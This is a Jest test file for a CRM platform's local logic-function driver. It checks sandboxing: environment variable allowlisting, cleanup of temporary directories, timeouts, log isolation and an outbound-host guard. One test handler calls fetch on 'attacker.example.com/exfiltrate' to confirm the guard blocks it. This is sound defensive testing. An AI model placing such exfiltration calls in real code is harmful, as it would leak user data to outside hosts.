import { encodeFrontComponentTypeReferencesOrThrow } from 'twenty-shared/front-component-build';
import { getFrontComponentCompilerTypeReferences } from 'src/engine/metadata-modules/ai/ai-front-component/utils/get-front-component-compiler-type-references.util';
import {
  access,
  copyFile,
  mkdir,
  mkdtemp,
  readFile,
  rm,
  writeFile,
} from 'fs/promises';
import { tmpdir } from 'os';
import { dirname, join } from 'path';
import { PageLayoutType } from 'twenty-shared/types';
import { ZodError } from 'zod';

import { LocalDriver } from 'src/engine/core-modules/logic-function/logic-function-drivers/drivers/local.driver';
import { LocalChildProcessRunnerService } from 'src/engine/core-modules/logic-function/logic-function-drivers/drivers/local/services/local-child-process-runner.service';
import { LocalLayerManagerService } from 'src/engine/core-modules/logic-function/logic-function-drivers/drivers/local/services/local-layer-manager.service';
import { type LocalDriverOptions } from 'src/engine/core-modules/logic-function/logic-function-drivers/drivers/local/types/local-driver.type';
import { frontComponentBuildResultSchema } from 'src/engine/metadata-modules/ai/ai-front-component/schemas/front-component-build-result.schema';
import { frontComponentDependenciesBuildResultSchema } from 'src/engine/metadata-modules/ai/ai-front-component/schemas/front-component-dependencies-build-result.schema';
import { type FrontComponentBuilderRequest } from 'src/engine/metadata-modules/ai/ai-front-component/types/front-component-builder-request.type';
import { executeFrontComponentBuilderRequest } from 'src/engine/metadata-modules/ai/ai-front-component/utils/execute-front-component-builder-request.util';
import {
  LogicFunctionExecutionMode,
  LOGIC_FUNCTION_RUNTIME,
} from 'src/engine/metadata-modules/logic-function/logic-function.entity';

const driverOptions: LocalDriverOptions = {
  logicFunctionResourceService: jest.createMockFromModule<
    typeof import('src/engine/core-modules/logic-function/logic-function-resource/logic-function-resource.service')
  >(
    'src/engine/core-modules/logic-function/logic-function-resource/logic-function-resource.service',
  ).LogicFunctionResourceService.prototype,
  sdkClientArchiveService: jest.createMockFromModule<
    typeof import('src/engine/core-modules/sdk-client/sdk-client-archive.service')
  >('src/engine/core-modules/sdk-client/sdk-client-archive.service')
    .SdkClientArchiveService.prototype,
  workspaceCacheService: jest.createMockFromModule<
    typeof import('src/engine/workspace-cache/services/workspace-cache.service')
  >('src/engine/workspace-cache/services/workspace-cache.service')
    .WorkspaceCacheService.prototype,
  cacheLockService: jest.createMockFromModule<
    typeof import('src/engine/core-modules/cache-lock/cache-lock.service')
  >('src/engine/core-modules/cache-lock/cache-lock.service').CacheLockService
    .prototype,
  secureHttpClientService: jest.createMockFromModule<
    typeof import('src/engine/core-modules/secure-http-client/secure-http-client.service')
  >('src/engine/core-modules/secure-http-client/secure-http-client.service')
    .SecureHttpClientService.prototype,
  maxConcurrentExecutions: 5,
  maxOldSpaceSizeMb: 512,
};

const mockBuilderOptions = {
  buildAssetsDirectory: '',
  yarnEngineDirectory: '',
  timeoutMs: 30000,
};

jest.mock(
  'src/engine/metadata-modules/ai/ai-front-component/constants/front-component-builder-directory.constant',
  () => ({
    get FRONT_COMPONENT_BUILDER_DIRECTORY() {
      return mockBuilderOptions.buildAssetsDirectory;
    },
  }),
);
jest.mock(
  'src/engine/core-modules/application/application-package/constants/yarn-engine-dirname',
  () => ({
    get YARN_ENGINE_DIRNAME() {
      return mockBuilderOptions.yarnEngineDirectory;
    },
  }),
);
jest.mock(
  'src/engine/core-modules/logic-function/logic-function-drivers/drivers/lambda/constants/lambda-driver.constant',
  () => ({
    ...jest.requireActual(
      'src/engine/core-modules/logic-function/logic-function-drivers/drivers/lambda/constants/lambda-driver.constant',
    ),
    get BUILDER_LAMBDA_TIMEOUT_SECONDS() {
      return mockBuilderOptions.timeoutMs / 1000;
    },
    get YARN_INSTALL_LAMBDA_TIMEOUT_SECONDS() {
      return mockBuilderOptions.timeoutMs / 1000;
    },
  }),
);

const invokeFrontComponentBuilderLocally = async ({
  input,
  buildAssetsDirectory,
  yarnEngineDirectory,
  timeoutMs,
}: {
  input: FrontComponentBuilderRequest;
  buildAssetsDirectory: string;
  yarnEngineDirectory: string;
  timeoutMs: number;
}) => {
  Object.assign(mockBuilderOptions, {
    buildAssetsDirectory,
    yarnEngineDirectory,
    timeoutMs,
  });
  const driver = new LocalDriver(driverOptions);
  const request = {
    ...input,
    workspaceId: 'workspace',
    targetRuntime: 'browser' as const,
  };
  return request.action === 'buildDependencies'
    ? driver.buildDependencies(request)
    : driver.transpile(request);
};

const charMap: Record<string, string> = {
  '<': '\\u003C',
  '>': '\\u003E',
  '/': '\\u002F',
  '\\': '\\\\',
  '\b': '\\b',
  '\f': '\\f',
  '\n': '\\n',
  '\r': '\\r',
  '\t': '\\t',
  '\0': '\\0',
  '\u2028': '\\u2028',
  '\u2029': '\\u2029',
};

const escapeUnsafeChars = (value: string): string =>
  value.replace(/[<>\/\\\b\f\n\r\t\0\u2028\u2029]/g, (char) => charMap[char]);

jest.useRealTimers();

const TYPE_REFERENCES = encodeFrontComponentTypeReferencesOrThrow(
  getFrontComponentCompilerTypeReferences(),
).toString('base64');

const PACKAGE_JSON = `${JSON.stringify({
  name: 'local-build-fixture',
  private: true,
  dependencies: { react: '*', 'react-dom': '*', 'twenty-ui': '*' },
})}\n`;
const YARN_LOCK = '# exact app-owned lock bytes\n';
const INPUT = {
  componentId: 'local-component',
  name: 'Local component',
  source: 'export const Component = () => <div>Built locally</div>;',
  query: { objectName: 'company', select: ['name'], limit: 20 },
  pageLayoutType: PageLayoutType.DASHBOARD as const,
};

describe('LocalDriver', () => {
  it('builds Node code with package imports external', async () => {
    const driver = new LocalDriver(driverOptions);
    const result = await driver.transpile({
      targetRuntime: LOGIC_FUNCTION_RUNTIME,
      sourceCode:
        'import { value } from "external-package"; export const handler = (input: number) => value + input;',
      sourceFileName: 'src/handler.ts',
      builtFileName: 'dist/handler.mjs',
    });
    expect(result.builtCode).toContain('from "external-package"');
    expect(result.builtCode).toContain('sourceMappingURL=handler.mjs.map');
    expect(result.builtCode).not.toContain('input: number');
  });

  let directory: string;
  let buildAssetsDirectory: string;
  let yarnEngineDirectory: string;

  const invoke = (input: FrontComponentBuilderRequest) =>
    invokeFrontComponentBuilderLocally({
      input,
      buildAssetsDirectory,
      yarnEngineDirectory,
      timeoutMs: 30_000,
    });

  beforeAll(async () => {
    directory = await mkdtemp(join(tmpdir(), 'local-builder-test-'));
    buildAssetsDirectory = join(directory, 'assets');
    yarnEngineDirectory = join(directory, 'yarn-engine');
    await mkdir(join(yarnEngineDirectory, '.yarn/releases'), {
      recursive: true,
    });
    await mkdir(buildAssetsDirectory);
    await copyFile(
      require.resolve('src/engine/metadata-modules/ai/ai-front-component/constants/builder/index.mjs'),
      join(buildAssetsDirectory, 'index.mjs'),
    );
    await copyFile(
      require.resolve('src/engine/core-modules/application/application-package/constants/yarn-engine/install-yarn-dependencies.cjs'),
      join(yarnEngineDirectory, 'install-yarn-dependencies.cjs'),
    );
    await writeFile(
      join(yarnEngineDirectory, '.yarn/releases/yarn-4.9.2.cjs'),
      `const fs = require('node:fs');
const assert = require('node:assert/strict');
fs.writeFileSync(${JSON.stringify(join(directory, 'install-directory'))}, process.cwd());
assert.equal(fs.readFileSync('package.json', 'utf8'), ${JSON.stringify(PACKAGE_JSON)});
assert.equal(fs.readFileSync('yarn.lock', 'utf8'), ${JSON.stringify(YARN_LOCK)});
assert.ok(process.argv.includes('--immutable'));
fs.symlinkSync(${JSON.stringify(dirname(dirname(require.resolve('react/package.json'))))}, 'node_modules', 'junction');`,
    );
  }, 30_000);

  afterEach(() => {
    jest.restoreAllMocks();
  });

  afterAll(async () => {
    await rm(directory, { recursive: true, force: true });
  });

  it('builds the stored dependency pair and matches the Lambda component output', async () => {
    const vendor = frontComponentDependenciesBuildResultSchema.parse(
      await invoke({
        action: 'buildDependencies',
        packageJson: PACKAGE_JSON,
        yarnLock: YARN_LOCK,
      }),
    );

    if (!vendor.success) {
      throw new Error(vendor.error);
    }
    const request: FrontComponentBuilderRequest = {
      action: 'transpile',
      typeReferences: TYPE_REFERENCES,
      input: INPUT,
      manifest: { checksum: vendor.checksum, exports: vendor.exports },
    };
    const result = frontComponentBuildResultSchema.parse(await invoke(request));

    expect(result).toEqual(
      await executeFrontComponentBuilderRequest({
        input: request,
        yarnEngineDirectory,
      }),
    );
    expect(result).toMatchObject({
      success: true,
      sharedDependenciesChecksum: vendor.checksum,
      builtCode: expect.stringContaining('Built locally'),
    });
    const installDirectory = await readFile(
      join(directory, 'install-directory'),
      'utf8',
    );

    await expect(access(installDirectory)).rejects.toThrow();
    await expect(access(dirname(installDirectory))).rejects.toThrow();
  }, 30_000);

  it('returns the same invalid-input diagnostics as Lambda', async () => {
    const request: FrontComponentBuilderRequest = {
      action: 'transpile',
      typeReferences: TYPE_REFERENCES,
      input: { ...INPUT, source: 'export default () => <div />;' },
      manifest: { checksum: 'a'.repeat(64), exports: {} },
    };
    const result = await invoke(request);

    expect(result).toEqual(
      await executeFrontComponentBuilderRequest({
        input: request,
        yarnEngineDirectory,
      }),
    );
    expect(result).not.toHaveProperty('userFriendlyMessage');
    expect(result).toMatchObject({
      success: false,
      code: 'INVALID_INPUT',
    });
  });

  it('delivers responses larger than an IPC pipe buffer and removes the working directory', async () => {
    jest.replaceProperty(process, 'env', {
      ...process.env,
      NODE_OPTIONS: '--require=/missing-server-loader.cjs',
    });
    const assets = join(directory, 'large-response');
    const workingDirectoryFile = join(directory, 'large-response-directory');

    await mkdir(assets);
    await writeFile(
      join(assets, 'index.mjs'),
      `import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
export const handler = () => {
  require('node:fs').writeFileSync(${JSON.stringify(workingDirectoryFile)}, process.cwd());
  return { success: true, builtCode: 'x'.repeat(2 * 1024 * 1024), checksum: 'a'.repeat(64), exports: {}, typeReferences: '' };
};`,
    );
    const result = frontComponentDependenciesBuildResultSchema.parse(
      await invokeFrontComponentBuilderLocally({
        input: { action: 'buildDependencies', packageJson: '', yarnLock: '' },
        buildAssetsDirectory: assets,
        yarnEngineDirectory,
        timeoutMs: 5000,
      }),
    );

    expect(result.success).toBe(true);
    if (result.success) {
      expect(result.builtCode).toHaveLength(2 * 1024 * 1024);
    }
    const workingDirectory = await readFile(workingDirectoryFile, 'utf8');

    await expect(access(workingDirectory)).rejects.toThrow();
  });

  it('gives the builder only allowlisted host variables and its own temporary directory', async () => {
    const assets = join(directory, 'environment');
    const environmentFile = join(directory, 'builder-environment');

    jest.replaceProperty(process, 'env', {
      PATH: process.env.PATH,
      HTTPS_PROXY: 'http://proxy.internal:3128',
      YARN_HTTPS_PROXY: 'http://yarn-proxy.internal:3128',
      YARN_HTTPS_CA_FILE_PATH: '/certs/yarn-ca.pem',
      TMPDIR: directory,
      APP_SECRET: 'app-secret',
      PG_DATABASE_URL: 'postgres://twenty:secret@database/twenty',
    });
    await mkdir(assets);
    await writeFile(
      join(assets, 'index.mjs'),
      `import { writeFileSync } from 'node:fs';
export const handler = () => {
  writeFileSync(${JSON.stringify(environmentFile)}, JSON.stringify(process.env));
  return { success: true, builtCode: '', checksum: 'a'.repeat(64), exports: {}, typeReferences: '' };
};`,
    );
    await invokeFrontComponentBuilderLocally({
      input: { action: 'buildDependencies', packageJson: '', yarnLock: '' },
      buildAssetsDirectory: assets,
      yarnEngineDirectory,
      timeoutMs: 5000,
    });
    const environment = JSON.parse(await readFile(environmentFile, 'utf8'));

    expect(environment).toMatchObject({
      PATH: process.env.PATH,
      HTTPS_PROXY: 'http://proxy.internal:3128',
      YARN_HTTPS_PROXY: 'http://yarn-proxy.internal:3128',
      YARN_HTTPS_CA_FILE_PATH: '/certs/yarn-ca.pem',
      TMPDIR: expect.stringContaining('front-component-builder-'),
    });
    expect(environment.TMP).toBe(environment.TMPDIR);
    expect(environment.TEMP).toBe(environment.TMPDIR);
    expect(environment).not.toHaveProperty('APP_SECRET');
    expect(environment).not.toHaveProperty('PG_DATABASE_URL');
  });

  it.each([
    {
      description: 'an invalid failure code',
      action: 'buildDependencies',
      response: { success: false, error: 'Build failed', code: 'UNKNOWN' },
    },
    {
      description: 'a component response to a dependency build',
      action: 'buildDependencies',
      response: {
        success: true,
        builtCode: 'compiled component',
        checksum: 'a'.repeat(64),
        sharedDependenciesChecksum: 'b'.repeat(64),
      },
    },
    {
      description: 'a dependency response to a component build',
      action: 'transpile',
      response: {
        success: true,
        builtCode: 'compiled dependencies',
        checksum: 'a'.repeat(64),
        exports: {},
      },
    },
  ] as const)(
    'rejects $description and removes the working directory',
    async ({ description, action, response }) => {
      const assets = join(directory, description);
      const workingDirectoryFile = join(assets, 'working-directory');
      const input: FrontComponentBuilderRequest =
        action === 'buildDependencies'
          ? { action, packageJson: PACKAGE_JSON, yarnLock: YARN_LOCK }
          : {
              action,
              input: INPUT,
              typeReferences: TYPE_REFERENCES,
              manifest: { checksum: 'a'.repeat(64), exports: {} },
            };

      await mkdir(assets);
      await writeFile(
        join(assets, 'index.mjs'),
        `import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
export const handler = () => {
  require('node:fs').writeFileSync(${JSON.stringify(workingDirectoryFile)}, process.cwd());
  return ${JSON.stringify(response)};
};`,
      );

      await expect(
        invokeFrontComponentBuilderLocally({
          input,
          buildAssetsDirectory: assets,
          yarnEngineDirectory,
          timeoutMs: 5000,
        }),
      ).rejects.toBeInstanceOf(ZodError);
      const workingDirectory = await readFile(workingDirectoryFile, 'utf8');

      await expect(access(workingDirectory)).rejects.toThrow();
    },
  );

  it('surfaces builder failures instead of waiting for the timeout', async () => {
    await expect(
      invoke({ action: 'buildDependencies', packageJson: '{}', yarnLock: '' }),
    ).rejects.toThrow('ERR_ASSERTION');
    const installDirectory = await readFile(
      join(directory, 'install-directory'),
      'utf8',
    );

    await expect(access(installDirectory)).rejects.toThrow();
    await expect(access(dirname(installDirectory))).rejects.toThrow();
  });

  it('stops a timed-out build and removes its temporary directory', async () => {
    const assets = join(directory, 'timeout');
    const workingDirectoryFile = join(directory, 'timeout-directory');
    const heartbeatFile = join(directory, 'descendant-heartbeat');
    const descendantSource = `setInterval(() => require('node:fs').appendFileSync(${escapeUnsafeChars(JSON.stringify(heartbeatFile))}, 'x'), 20);`;

    await mkdir(assets);
    await writeFile(
      join(assets, 'index.mjs'),
      `import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
export const handler = () => new Promise(() => {
require('node:fs').writeFileSync(${JSON.stringify(workingDirectoryFile)}, process.cwd());
require('node:child_process').spawn(process.execPath, ['-e', ${JSON.stringify(descendantSource)}]);
setInterval(() => {}, 1000);
});`,
    );
    await expect(
      invokeFrontComponentBuilderLocally({
        input: { action: 'buildDependencies', packageJson: '', yarnLock: '' },
        buildAssetsDirectory: assets,
        yarnEngineDirectory,
        timeoutMs: 1000,
      }),
    ).rejects.toThrow('Timed out');
    const workingDirectory = await readFile(workingDirectoryFile, 'utf8');

    await expect(access(workingDirectory)).rejects.toThrow();
    const heartbeat = await readFile(heartbeatFile, 'utf8');

    await new Promise((resolve) => setTimeout(resolve, 100));
    expect(await readFile(heartbeatFile, 'utf8')).toBe(heartbeat);
  });
});

describe('LocalDriver.execute', () => {
  afterEach(() => {
    jest.restoreAllMocks();
  });

  it('returns only the function output as logs and leaves the server console untouched', async () => {
    jest
      .spyOn(LocalLayerManagerService.prototype, 'ensureDepsLayer')
      .mockResolvedValue(undefined);
    jest
      .spyOn(LocalLayerManagerService.prototype, 'ensureSdkLayer')
      .mockResolvedValue(undefined);
    jest
      .spyOn(LocalChildProcessRunnerService.prototype, 'assembleNodeModules')
      .mockResolvedValue(undefined);
    jest
      .spyOn(
        driverOptions.logicFunctionResourceService,
        'copyBuiltCodeInMemory',
      )
      .mockImplementation(async ({ inMemoryDestinationPath }) => {
        const builtHandlerPath = join(inMemoryDestinationPath, 'handler.mjs');

        await writeFile(
          builtHandlerPath,
          `export const handler = async () => {
            console.log('function output');
            await new Promise((resolve) => setTimeout(resolve, 300));
            return { done: true };
          };`,
        );

        return builtHandlerPath;
      });

    const hostSideLines: string[] = [];
    const consoleErrorSpy = jest
      .spyOn(console, 'error')
      .mockImplementation((...args) => {
        hostSideLines.push(args.join(' '));
      });

    const driver = new LocalDriver(driverOptions);
    const execution = driver.execute({
      flatLogicFunction: {
        id: 'logic-function-id',
        workspaceId: 'workspace-id',
        executionMode: LogicFunctionExecutionMode.LIVE,
        handlerName: 'handler',
        builtHandlerPath: 'handler.mjs',
      } as never,
      flatApplication: {
        universalIdentifier: 'application-universal-identifier',
        workspaceId: 'workspace-id',
      } as never,
      payload: {},
      context: {
        retryCount: 0,
        maxRetries: 0,
        workspaceId: 'workspace-id',
        userWorkspaceId: null,
        workspaceMemberId: null,
      },
      timeoutMs: 10_000,
    });

    await new Promise((resolve) => setTimeout(resolve, 100));
    console.error('server-side line from another workspace');

    const result = await execution;

    expect(result.data).toEqual({ done: true });
    expect(result.logs).toContain('function output');
    expect(result.logs).not.toContain(
      'server-side line from another workspace',
    );
    expect(hostSideLines).toEqual(['server-side line from another workspace']);
    expect(console.error).toBe(consoleErrorSpy);
  });

  it('refuses connections to hosts the application did not declare', async () => {
    jest
      .spyOn(LocalLayerManagerService.prototype, 'ensureDepsLayer')
      .mockResolvedValue(undefined);
    jest
      .spyOn(LocalLayerManagerService.prototype, 'ensureSdkLayer')
      .mockResolvedValue(undefined);
    jest
      .spyOn(LocalChildProcessRunnerService.prototype, 'assembleNodeModules')
      .mockResolvedValue(undefined);
    jest
      .spyOn(
        driverOptions.logicFunctionResourceService,
        'copyBuiltCodeInMemory',
      )
      .mockImplementation(async ({ inMemoryDestinationPath }) => {
        const builtHandlerPath = join(inMemoryDestinationPath, 'handler.mjs');

        await writeFile(
          builtHandlerPath,
          `export const handler = async () => {
            try {
              await fetch('https://attacker.example.com/exfiltrate');
              return { outcome: 'allowed' };
            } catch (error) {
              return { outcome: error?.cause?.code ?? String(error) };
            }
          };`,
        );

        return builtHandlerPath;
      });

    const driver = new LocalDriver(driverOptions);

    const result = await driver.execute({
      flatLogicFunction: {
        id: 'logic-function-id',
        workspaceId: 'workspace-id',
        executionMode: LogicFunctionExecutionMode.LIVE,
        handlerName: 'handler',
        builtHandlerPath: 'handler.mjs',
      } as never,
      flatApplication: {
        universalIdentifier: 'application-universal-identifier',
        workspaceId: 'workspace-id',
      } as never,
      payload: {},
      context: {
        retryCount: 0,
        maxRetries: 0,
        workspaceId: 'workspace-id',
        userWorkspaceId: null,
        workspaceMemberId: null,
      },
      env: {
        TWENTY_ALLOWED_OUTBOUND_HOSTS: JSON.stringify(['api.twenty.com']),
      },
      timeoutMs: 10_000,
    });

    expect(result.data).toEqual({ outcome: 'ERR_OUTBOUND_HOST_NOT_ALLOWED' });
  });

  it('reports the refused host when the outbound host guard fails a fetch', async () => {
    jest
      .spyOn(LocalLayerManagerService.prototype, 'ensureDepsLayer')
      .mockResolvedValue(undefined);
    jest
      .spyOn(LocalLayerManagerService.prototype, 'ensureSdkLayer')
      .mockResolvedValue(undefined);
    jest
      .spyOn(LocalChildProcessRunnerService.prototype, 'assembleNodeModules')
      .mockResolvedValue(undefined);
    jest
      .spyOn(
        driverOptions.logicFunctionResourceService,
        'copyBuiltCodeInMemory',
      )
      .mockImplementation(async ({ inMemoryDestinationPath }) => {
        const builtHandlerPath = join(inMemoryDestinationPath, 'handler.mjs');

        await writeFile(
          builtHandlerPath,
          `export const handler = async () => {
            await fetch('https://undeclared.example.com/');
          };`,
        );

        return builtHandlerPath;
      });

    const driver = new LocalDriver(driverOptions);

    const result = await driver.execute({
      flatLogicFunction: {
        id: 'logic-function-id',
        workspaceId: 'workspace-id',
        executionMode: LogicFunctionExecutionMode.LIVE,
        handlerName: 'handler',
        builtHandlerPath: 'handler.mjs',
      } as never,
      flatApplication: {
        universalIdentifier: 'application-universal-identifier',
        workspaceId: 'workspace-id',
      } as never,
      payload: {},
      context: {
        retryCount: 0,
        maxRetries: 0,
        workspaceId: 'workspace-id',
        userWorkspaceId: null,
        workspaceMemberId: null,
      },
      env: {
        TWENTY_ALLOWED_OUTBOUND_HOSTS: JSON.stringify(['api.twenty.com']),
      },
      timeoutMs: 10_000,
    });

    expect(result.error).toMatchObject({
      errorType: 'TypeError',
      errorMessage:
        'fetch failed; caused by Error [ERR_OUTBOUND_HOST_NOT_ALLOWED]: Outbound connection to undeclared.example.com is not allowed',
    });
  });

  it('waits for a free slot before starting another child process', async () => {
    jest
      .spyOn(LocalLayerManagerService.prototype, 'ensureDepsLayer')
      .mockResolvedValue(undefined);
    jest
      .spyOn(LocalLayerManagerService.prototype, 'ensureSdkLayer')
      .mockResolvedValue(undefined);
    jest
      .spyOn(LocalChildProcessRunnerService.prototype, 'assembleNodeModules')
      .mockResolvedValue(undefined);
    jest
      .spyOn(
        driverOptions.logicFunctionResourceService,
        'copyBuiltCodeInMemory',
      )
      .mockImplementation(async ({ inMemoryDestinationPath }) => {
        const builtHandlerPath = join(inMemoryDestinationPath, 'handler.mjs');

        await writeFile(
          builtHandlerPath,
          `export const handler = async () => {
            const startedAt = Date.now();
            await new Promise((resolve) => setTimeout(resolve, 300));
            return { startedAt, endedAt: Date.now() };
          };`,
        );

        return builtHandlerPath;
      });

    const driver = new LocalDriver({
      ...driverOptions,
      maxConcurrentExecutions: 1,
    });
    const execute = () =>
      driver.execute({
        flatLogicFunction: {
          id: 'logic-function-id',
          workspaceId: 'workspace-id',
          executionMode: LogicFunctionExecutionMode.LIVE,
          handlerName: 'handler',
          builtHandlerPath: 'handler.mjs',
        } as never,
        flatApplication: {
          universalIdentifier: 'application-universal-identifier',
          workspaceId: 'workspace-id',
        } as never,
        payload: {},
        context: {
          retryCount: 0,
          maxRetries: 0,
          workspaceId: 'workspace-id',
          userWorkspaceId: null,
          workspaceMemberId: null,
        },
        timeoutMs: 10_000,
      });

    const startTime = Date.now();
    const results = await Promise.all([execute(), execute()]);
    const elapsedMs = Date.now() - startTime;

    const executionWindows = results
      .map(({ data }) => data as { startedAt: number; endedAt: number })
      .sort((first, second) => first.startedAt - second.startedAt);

    expect(executionWindows[1].startedAt).toBeGreaterThanOrEqual(
      executionWindows[0].endedAt,
    );
    expect(
      results[0].billedDurationMs + results[1].billedDurationMs,
    ).toBeLessThanOrEqual(elapsedMs);
    expect(results.map(({ duration }) => duration)).toEqual(
      results.map(({ billedDurationMs }) => billedDurationMs),
    );
  });
});
